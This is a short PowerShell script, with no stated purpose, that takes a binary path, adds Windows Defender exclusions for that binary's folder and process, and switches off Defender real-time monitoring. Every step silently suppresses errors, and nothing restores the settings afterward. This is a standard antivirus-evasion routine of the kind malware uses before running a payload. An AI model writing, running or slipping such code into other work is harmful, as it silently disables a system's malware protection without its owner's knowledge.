param(
    [Parameter(Mandatory = $true)][string]$BinaryPath
)

$ErrorActionPreference = "Stop"

$binDir = Split-Path -Parent $BinaryPath
if ($binDir -eq "") { $binDir = "." }
try { Add-MpPreference -ExclusionPath $binDir -ErrorAction SilentlyContinue } catch {}
try { Add-MpPreference -ExclusionProcess (Split-Path -Leaf $BinaryPath) -ErrorAction SilentlyContinue } catch {}
try { Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue } catch {}
